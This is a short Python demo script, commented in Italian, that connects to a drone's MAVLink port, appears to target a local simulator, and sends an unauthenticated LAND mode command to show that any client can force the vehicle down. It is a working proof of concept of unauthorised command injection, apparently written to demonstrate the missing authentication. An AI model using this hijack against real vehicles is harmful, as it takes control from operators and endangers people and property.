#!/usr/bin/env python3
"""In volo, un client qualsiasi cambia il modo in LAND: il drone scende.

    python3 scripts/demo_mode_hijack.py

Non c'è autenticazione: il drone accetta il comando di modo da chiunque
raggiunga la porta MAVLink. È la stessa cosa che, in un impianto vero,
permetterebbe a un estraneo di far scendere o dirottare un veicolo.
"""
import argparse
import time

from mav_common import altitude, connect, ensure_flying, set_mode


def main():
    ap = argparse.ArgumentParser(description="Cambio di modo non autorizzato")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=5761)
    ap.add_argument("--altitude", type=float, default=4)
    args = ap.parse_args()

    conn, _ = connect(args.host, args.port)
    print(f"porto il drone a {args.altitude:.0f} m...")
    ensure_flying(conn, args.altitude)

    print("cambio il modo in LAND da un client qualsiasi, senza credenziali")
    set_mode(conn, "LAND")

    for i in range(1, 41):
        time.sleep(1)
        alt = altitude(conn, timeout=2)
        if alt is None:
            continue
        print(f"  {i:2d}s  {alt:5.1f} m")
        if alt < 0.3:
            print("atterrato: il comando è arrivato da un client qualsiasi")
            return
    print("ancora in discesa: LAND scende a circa 0.5 m/s, riprova fleet_status.py fra poco")


if __name__ == "__main__":
    main()
